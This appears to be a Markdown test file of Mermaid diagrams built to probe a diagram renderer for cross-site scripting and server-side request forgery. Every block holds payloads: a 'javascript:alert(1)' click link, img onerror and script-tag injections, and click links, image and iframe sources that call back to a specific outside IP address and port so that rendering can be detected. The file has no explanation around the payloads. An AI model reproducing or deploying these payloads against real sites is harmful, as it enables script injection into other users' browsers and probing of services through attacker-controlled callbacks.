# Mermaid XSS Test

```mermaid
graph TD
    A[Start] -->|Click me| B[Process]
    B --> C{Decision}
    C -->|Yes| D[End]
    C -->|No| E[Loop]
    click A "javascript:alert(1)" "JS click"
    click B "http://159.100.250.236:9876/mermaid-ssrf" "SSRF test"
    click C callback "Callback test"
```

```mermaid
sequenceDiagram
    participant A as Alice<img src=x onerror=alert(1)>
    participant B as Bob
    A->>B: Hello
    Note over A,B: <script>alert(1)</script>
```

```mermaid
flowchart TD
    A["<img src='http://159.100.250.236:9876/mermaid-img'>"]
    B["<iframe src='http://159.100.250.236:9876/mermaid-iframe'>"]
    A --> B
```
